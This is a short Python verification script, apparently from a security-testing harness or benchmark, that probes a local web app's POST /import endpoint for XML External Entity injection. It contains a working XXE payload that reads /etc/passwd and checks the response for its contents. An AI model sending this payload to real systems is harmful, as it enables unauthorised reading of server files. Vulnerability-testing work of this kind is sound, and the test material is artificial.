"""v09_xxe_import.py — XXE via /import (form field xml_content)."""
import requests
from common import run

B = "http://localhost:8000"
MARK = "root:x:0:0"
XML = ('<?xml version="1.0"?>\n'
       '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
       '<import><post><title>&xxe;</title><content>test</content></post></import>')


def _homepage():
    try:
        return requests.get(f"{B}/", timeout=10).text or ""
    except requests.RequestException:
        return ""


def verify():
    url = f"{B}/import"
    try:
        r = requests.post(url, data={"xml_content": XML}, timeout=10)
    except requests.RequestException as e:
        return "INCONCLUSIVE", {"request": f"POST {url} xml_content=<xxe>", "error": str(e)}
    body = r.text or ""
    for where, text in (("response", body), ("homepage", _homepage())):
        if MARK in text:
            i = text.find(MARK)
            return "CONFIRMED", {"request": f"POST {url} xml_content=<xxe>",
                                 "status": r.status_code, "proof": f"{where}: {text[i:i+60]}"}
    v = "REFUTED" if r.status_code == 200 else "INCONCLUSIVE"
    return v, {"request": f"POST {url} xml_content=<xxe>", "status": r.status_code, "proof": body[:200]}


run({
    "name": "XXE (Import)",
    "cwe": "CWE-611",
    "owasp": "A05 Injection",
    "endpoint": "POST /import",
    "question": ("A web app endpoint POST /import takes an 'xml_content' field and parses it "
                 "server-side as XML. Does this likely have an XXE (XML External Entity) vulnerability?"),
    "verify": verify,
})
